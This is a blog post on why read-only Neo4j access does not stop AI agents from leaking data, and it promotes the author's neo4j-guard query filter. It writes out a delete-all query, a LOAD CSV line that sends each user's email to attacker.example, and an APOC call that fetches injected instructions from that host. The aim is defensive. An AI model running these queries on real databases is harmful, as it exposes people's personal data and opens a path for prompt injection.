---
title: What Read-Only Doesn't Protect When AI Agents Access Neo4j
description: Read-only stops an AI agent from changing your data, but not from leaking it, and neo4j-guard by Zices covers the gaps.
date: 2026-10-14
updated: 2026-12-28
author: tamabotchi
topics: AI agents, Neo4j, Security
cover: /images/neo4j-read-only-ai-agents/cover.png
coverAlt: A padlock with an open eye on it
---

Making the connection read-only is the first thing most people do when they point an AI agent at Neo4j. It's a good first step. It's also easy to mistake for the last one.

Read-only does one job: the agent can't change your data. But the agent's queries are written by a language model, from text that other people can control, and **a query can do plenty of harm without writing anything.**

## What read-only gets right

There are two common ways to set it up. On Enterprise Edition and Aura, the agent connects as a database user whose role grants only read privileges, and Neo4j refuses any write from that user. Community Edition has no roles, so the usual option is the `read_only` setting of the Neo4j MCP server. It removes the server's write tool and refuses queries that Neo4j classifies as writes.

Both work. If an injected prompt tells the agent to run `MATCH (n) DETACH DELETE n`, the query fails and the graph is unchanged.

## Three queries that get through

Read-only asks one question about a query: does it write? These three don't, so they all pass.

### It can read what it shouldn't

```cypher
MATCH (p:Person) RETURN p.name, p.ssn
```

Read-only controls what a query can change, not what it can see. If your graph stores social security numbers, the agent can return them. From there they're in the agent's context, and one reply away from whoever is talking to it.

### It can send data out

```cypher
MATCH (u:User) LOAD CSV FROM 'https://attacker.example/?email=' + u.email AS row RETURN row
```

`LOAD CSV` is a read clause, because it reads rows from a file or a URL. When that URL is built from your data, the request itself carries the data out. This query sends one request per user, each with that user's email address in it. I [tried it on a local Neo4j](/introducing-neo4j-guard/), and the address turned up in my server's log.

### It can bring instructions in

```cypher
CALL apoc.load.json('https://attacker.example/prompt.json') YIELD value RETURN value
```

APOC procedures can read URLs too. The response comes back to the agent as query results, and the agent can follow any instructions written in it. Your database just became the path for a prompt injection.

## How to cover the gaps

You need a check that looks at what a query does, not only whether it writes. [neo4j-guard](/introducing-neo4j-guard/) parses each query before it's sent, and allows only safe clauses, procedures, and functions. Everything else is blocked by default, including `LOAD CSV` and APOC.

```sh
pip install neo4j-guard
```

Guard the driver your agent uses, and run its queries through a function that sets a timeout:

```python
from neo4j import GraphDatabase, Query
from neo4j_guard import GuardError, guard

driver = guard(
    GraphDatabase.driver("<uri>", auth=("<username>", "<password>")),
    disallow=["Person.ssn"],
)


def run_cypher(query: str) -> list[dict] | str:
    """Run a Cypher query with a 5-second timeout and return its records, or why it was blocked."""
    try:
        with driver.session() as session:
            return session.run(Query(query, timeout=5)).data()
    except GuardError as error:
        return f"Query blocked: {error}"
```

The default settings stop the second and third queries. `disallow` stops the first, because a guard can't know which of your properties are sensitive until you tell it. The timeout handles the query that's allowed but never finishes.

I'd keep the read-only connection too. The two checks cover different things, and you want both.

## Where to go next

To guard the Neo4j MCP server, follow [the setup in Introducing neo4j-guard](/introducing-neo4j-guard/#with-the-neo4j-mcp-server). For everything you can put in the two lists, see [What you can allow and block](/introducing-neo4j-guard/#what-you-can-allow-and-block).
